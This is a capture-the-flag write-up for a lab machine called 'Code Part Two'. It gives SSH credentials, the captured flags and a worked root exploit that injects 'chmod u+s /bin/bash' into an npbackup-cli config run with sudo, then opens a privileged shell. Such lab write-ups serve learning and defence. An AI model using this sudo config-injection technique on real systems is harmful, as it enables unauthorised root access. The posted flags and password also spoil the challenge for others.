# Code Part Two - PWNED!

## Target Information
- **IP**: 10.10.11.82
- **OS**: Ubuntu 20.04.6 LTS
- **Difficulty**: easy

## Credentials
- **SSH**: marco:sweetangelbabylove

## Flags
- **User**: `c5579e80f226eabb81ff4fa100b34618`
- **Root**: `b1049a0b5357344df41c51f52add8da3`

---

## Privilege Escalation - TL;DR

### Vulnerability
User `marco` can run `/usr/local/bin/npbackup-cli` as root with NOPASSWD. NPBackup supports `pre_exec_commands` in config files that execute before backup operations.

### Exploit
```bash
# 1. Copy and modify config
cd /tmp
cp /home/marco/npbackup.conf /tmp/evil.conf

# 2. Add malicious pre_exec command
python3 << 'PYEOF'
with open('/tmp/evil.conf', 'r') as f:
    content = f.read()
content = content.replace('pre_exec_commands: []', 'pre_exec_commands:\n      - chmod u+s /bin/bash')
with open('/tmp/evil.conf', 'w') as f:
    f.write(content)
PYEOF

# 3. Run with sudo (makes bash SUID)
sudo /usr/local/bin/npbackup-cli -c /tmp/evil.conf --backup

# 4. Get root shell
/bin/bash -p

# 5. Profit
cat /root/root.txt
```

### Why It Works
1. `sudo -l` shows npbackup-cli can run as root
2. `-c` flag accepts custom config file path
3. Config file has `pre_exec_commands` array
4. Commands execute as root before backup
5. We make bash SUID, then spawn privileged shell

---

## Key Commands

```bash
# Enumeration
sudo -l
ls -la /usr/local/bin/npbackup-cli
cat /usr/local/bin/npbackup-cli
/usr/local/bin/npbackup-cli --help
cat /home/marco/npbackup.conf

# Exploitation
cd /tmp
cp /home/marco/npbackup.conf /tmp/evil.conf
# Modify evil.conf to add: pre_exec_commands: ["chmod u+s /bin/bash"]
sudo /usr/local/bin/npbackup-cli -c /tmp/evil.conf --backup
/bin/bash -p
```

---

## Files Saved
All enumeration and exploitation files in:
`/path/to/workspace/privesc/`

Key files:
- `PRIVESC_SUMMARY.md` - Complete writeup
- `QUICK_EXPLOIT.sh` - Automated exploit script
- `loot/root-flag.txt` - Root flag capture
- `manual/*.txt` - All enumeration output

---

## Learning Points

1. **Always check sudo -l** - First step in privesc
2. **Config file injection** - Backup tools often support command hooks
3. **SUID bash technique** - `chmod u+s /bin/bash` then `/bin/bash -p`
4. **GTFOBins** - Check for known sudo exploits
5. **Read the source** - Python script showed blocked flag, led us to other options

---

**Status**: ROOTED ✓
**Date**: 2025-12-15
**Time to Root**: ~20 minutes
